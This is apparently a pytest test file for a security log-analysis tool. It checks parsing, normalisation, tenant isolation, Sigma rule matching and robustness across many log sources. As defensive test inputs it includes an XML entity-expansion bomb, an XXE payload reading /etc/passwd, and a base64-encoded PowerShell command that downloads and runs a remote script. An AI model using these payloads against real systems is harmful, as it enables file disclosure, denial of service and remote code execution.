"""Parser tests against the sample-log library (Gate 1) plus robustness cases."""
from __future__ import annotations

import json
import random
from datetime import datetime, timezone
from pathlib import Path

import pytest
import yaml

from ala.detect.sigma.rule import build_rule
from ala.parsers import Normalizer, RawRecord, create_parser, known_source_types, native_fields
from ala.schema.event import get

SAMPLES = Path(__file__).resolve().parent / "data" / "samples"
MANIFEST = yaml.safe_load((SAMPLES / "manifest.yaml").read_text(encoding="utf-8"))


def _parse_file(entry: dict) -> list[dict]:
    lines = (SAMPLES / entry["file"]).read_text(encoding="utf-8").splitlines()
    types = entry.get("source_types")
    norm = Normalizer()
    events, failures = [], []
    for i, line in enumerate(lines):
        st = entry.get("source_type") or types[i]
        res = norm.normalize([RawRecord("tenant-a", f"src:{entry['file']}", st, line)])
        failures.extend(res.failures)
        events.extend(res.events)
    events.extend(norm.flush())
    assert not failures, f"parse failures in {entry['file']}: {failures}"
    return events


@pytest.mark.parametrize("entry", MANIFEST, ids=[e["file"] for e in MANIFEST])
def test_sample_library(entry):
    events = _parse_file(entry)
    assert len(events) == len(entry["expect"]), [get(e, "event.action") for e in events]
    for ev, expected in zip(events, entry["expect"]):
        for path, value in expected.items():
            actual = get(ev, path)
            assert actual == value, f"{entry['file']} {path}: expected {value!r}, got {actual!r}"
        assert get(ev, "ala.tenant") == "tenant-a"
        assert get(ev, "event.id", "").startswith("evt-")
        assert get(ev, "@timestamp", "").endswith("Z")


def test_event_ids_are_idempotent():
    entry = MANIFEST[0]
    ids1 = [get(e, "event.id") for e in _parse_file(entry)]
    ids2 = [get(e, "event.id") for e in _parse_file(entry)]
    assert ids1 == ids2


def test_tenant_comes_from_connector_not_payload():
    doc = {"@timestamp": "2026-11-26T10:00:00Z", "ala": {"tenant": "victim-tenant"}, "event": {"action": "x"}}
    res = Normalizer().normalize([RawRecord("attacker-tenant", "s1", "ecs", doc)])
    assert get(res.events[0], "ala.tenant") == "attacker-tenant"


def test_unparsable_records_are_quarantined_not_raised():
    recs = [RawRecord("t", "s", "windows", "<Event><bad"), RawRecord("t", "s", "aws_cloudtrail", "{not json"),
            RawRecord("t", "s", "syslog", "\x00\x01garbage"), RawRecord("t", "s", "nosuchtype", "x")]
    res = Normalizer().normalize(recs)
    assert len(res.failures) == 4 and not res.events


def test_xml_entity_expansion_is_refused():
    bomb = ('<?xml version="1.0"?><!DOCTYPE lolz [<!ENTITY lol "lol"><!ENTITY lol2 "&lol;&lol;&lol;&lol;">]>'
            '<Event><System><EventID>4625</EventID></System><EventData><Data Name="x">&lol2;</Data></EventData></Event>')
    res = Normalizer().normalize([RawRecord("t", "s", "windows", bomb)])
    assert res.failures and not res.events


def test_external_entity_is_refused():
    xxe = ('<?xml version="1.0"?><!DOCTYPE e [<!ENTITY x SYSTEM "file:///etc/passwd">]>'
           '<Event><System><EventID>4625</EventID></System><EventData><Data Name="x">&x;</Data></EventData></Event>')
    res = Normalizer().normalize([RawRecord("t", "s", "windows", xxe)])
    assert res.failures and not res.events


def test_oversized_and_deeply_nested_json_rejected():
    deep = "[" * 100000 + "]" * 100000
    big = '{"a":"' + "x" * (2 * 1024 * 1024) + '"}'
    res = Normalizer().normalize([RawRecord("t", "s", "aws_cloudtrail", deep), RawRecord("t", "s", "ecs", big)])
    assert len(res.failures) == 2


def test_fuzz_parsers_never_crash():
    rng = random.Random(1337)
    alphabet = "<>{}[]\"':=,;|\\/ \t\nabcdefXYZ0123456789.-_#@%&*()~`^$"
    norm = Normalizer()
    for st in ["windows", "syslog", "auditd", "dns", "firewall", "zeek", "suricata", "snort", "aws_cloudtrail",
               "aws_vpcflow", "azure", "gcp_audit", "k8s_audit", "ecs", "wazuh", "splunk", "generic"]:
        for _ in range(150):
            junk = "".join(rng.choice(alphabet) for _ in range(rng.randint(0, 300)))
            res = norm.normalize([RawRecord("t", f"fuzz-{st}", st, junk)])
            assert len(res.events) + len(res.failures) + res.skipped >= 0  # no exception escaped
    norm.flush()


def test_registry_covers_required_sources():
    required = {"windows", "sysmon", "syslog", "auditd", "dns", "zeek", "suricata", "snort", "firewall", "cef",
                "aws_cloudtrail", "aws_vpcflow", "aws_guardduty", "azure", "gcp_audit", "k8s_audit", "ecs", "wazuh",
                "splunk", "pcap"}
    assert required <= set(known_source_types())
    for name in required:
        assert create_parser(name) is not None


def test_splunk_result_routes_by_sourcetype_and_skips_own_alerts():
    raw = "Nov 26 10:40:05 web-01 sshd[2213]: Failed password for root from 203.0.113.50 port 40030 ssh2"
    res = Normalizer().normalize([
        RawRecord("t", "spl", "splunk", {"_raw": raw, "sourcetype": "linux_secure", "host": "web-01", "_cd": "1:2",
                                          "index": "os"}),
        RawRecord("t", "spl", "splunk", {"_raw": "{}", "sourcetype": "ala:alert", "index": "ala"}),
    ])
    assert len(res.events) == 1 and res.skipped == 1
    assert get(res.events[0], "event.action") == "ssh-login-failed"
    assert get(res.events[0], "ala.raw_event_id") == "os:1:2"


def test_guardduty_and_syslog_delegation():
    finding = {"detail-type": "GuardDuty Finding", "detail": {
        "id": "gd-1", "type": "UnauthorizedAccess:EC2/SSHBruteForce", "severity": 5.0, "title": "SSH brute force",
        "accountId": "1", "region": "us-east-1", "updatedAt": "2026-11-26T10:00:00Z",
        "service": {"action": {"networkConnectionAction": {"remoteIpDetails": {"ipAddressV4": "203.0.113.5"}}}}}}
    dns_line = "Nov 26 10:50:04 gw dnsmasq[900]: query[A] evil.example from 10.0.0.31"
    res = Normalizer().normalize([RawRecord("t", "gd", "aws_guardduty", finding),
                                  RawRecord("t", "sys", "syslog", dns_line)])
    assert get(res.events[0], "ala.external_alert.tactics") == ["initial-access"]
    assert get(res.events[0], "source.ip") == "203.0.113.5"
    assert get(res.events[1], "dns.question.name") == "evil.example"


def test_encoded_powershell_is_decoded_for_analysts():
    import base64

    from ala.enrich.enricher import Enricher
    payload = "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.7/a.ps1')"
    blob = base64.b64encode(payload.encode("utf-16-le")).decode()
    ev = {"host": {"name": "ws-1"}, "process": {"command_line": f"powershell.exe -NoP -w hidden -enc {blob}"}}
    out = Enricher().enrich(ev)
    assert out["ala"]["decoded_command"] == payload
    assert "decoded_command" not in Enricher().enrich({"process": {"command_line": "powershell.exe -File x.ps1"}})["ala"]


def test_json_lines_of_an_application():
    """One JSON object per line: its own time counts, its fields can be used in rules, and the line stays as it is."""
    got = datetime(2026, 12, 25, 12, 0, tzinfo=timezone.utc)

    def one(payload):
        res = Normalizer().normalize([RawRecord("t", "https:auth", "generic", payload, got)])
        assert len(res.events) == 1 and not res.failures, res.failures
        return res.events[0]

    line = '{"@timestamp":"2026-12-25T07:23:25Z","event":"login_failed","user":{"name":"eve"},"tags":["a"],"n":3}'
    ev = one(line)
    assert ev["@timestamp"] == "2026-12-25T07:23:25.000Z" and ev["message"] == line == ev["event"]["original"]
    rule = build_rule(yaml.safe_load("title: x\nid: x\nlogsource: {product: generic}\n"
                                     "detection: {s: {event: login_failed, user.name: eve, n: 3}, condition: s}"))
    assert rule.matches(ev) and not rule.matches(one(line.replace("eve", "ann")))
    assert ev["event"]["id"] == one(line)["event"]["id"], "the same line sent twice is one event"
    assert one('{"ts": 1782370800, "a": 1}')["@timestamp"].startswith("2026-06-25")
    for no_date in ('{"time": 0.053, "msg": "done"}', '{"time": "12:30", "msg": "x"}', '{"ts": true}', '{"ts": {"a": 1}}', '{"a": 1}'):
        assert one(no_date)["@timestamp"] == "2026-12-25T12:00:00.000Z", no_date
    for text in ('{"a": ', "{not json}", "[1, 2]", "plain words"):
        ev = one(text)
        assert ev["message"] == text and "native" not in ev["ala"]
    assert "ala" not in one('{"ala": {"user": {"privileged": true}}, "b": 1}')["ala"]["native"], "ALA's own fields cannot be faked"
    assert one({"message": "hello", "time": "2026-12-25T07:00:00Z", "k": 1})["message"] == "hello"


@pytest.mark.parametrize("line,ip,user,host", [
    ('{"client_ip": "203.0.113.7", "email": "eve@example.org", "hostname": "web-1"}', "203.0.113.7", "eve@example.org", "web-1"),
    ('{"ip": "203.0.113.7:51234", "user": "eve"}', "203.0.113.7", "eve", None),
    ('{"remote_addr": "::ffff:203.0.113.7", "username": " eve "}', "203.0.113.7", "eve", None),
    ('{"client_ip": "unknown", "ip": "203.0.113.7", "user": null, "user_name": "eve"}', "203.0.113.7", "eve", None),
    ('{"ip": {"a": 1}, "user": {"name": "eve"}, "hostname": 7}', None, None, None),
    ('{"ip": "not an address", "user": "", "hostname": [1]}', None, None, None),
    ('{"host": "dc01", "msg": "GET /"}', None, None, None),
])
def test_an_application_line_says_who_and_where(line, ip, user, host):
    """Under the names that applications commonly use. "host" may be what the client asked for, so it proves nothing."""
    ev = Normalizer().normalize([RawRecord("t", "app", "generic", line)]).events[0]
    assert (get(ev, "source.ip"), get(ev, "user.name"), get(ev, "host.name")) == (ip, user, host)


def test_the_original_fields_can_be_read_again_from_the_stored_line():
    """The stored event leaves them out, and a dry run needs them: every source type must give the same fields twice."""
    from _genlib import corpus
    seen = 0
    for kind, seeds in corpus().items():
        n = Normalizer()
        for ev in n.normalize([RawRecord("t", "s", kind, p) for p in seeds[:60]]).events + n.flush():
            native = get(ev, "ala.native")
            if native:
                seen += 1
                again = native_fields(get(ev, "ala.source.type"), get(ev, "event.original"))
                assert json.dumps(again, sort_keys=True, default=str) == json.dumps(native, sort_keys=True, default=str), kind
    assert seen > 400
    for kind, line in (("generic", "plain words"), ("generic", '{"a": '), ("aws_cloudtrail", "no json"), ("auditd", ""), ("no such type", "x")):
        assert native_fields(kind, line) is None
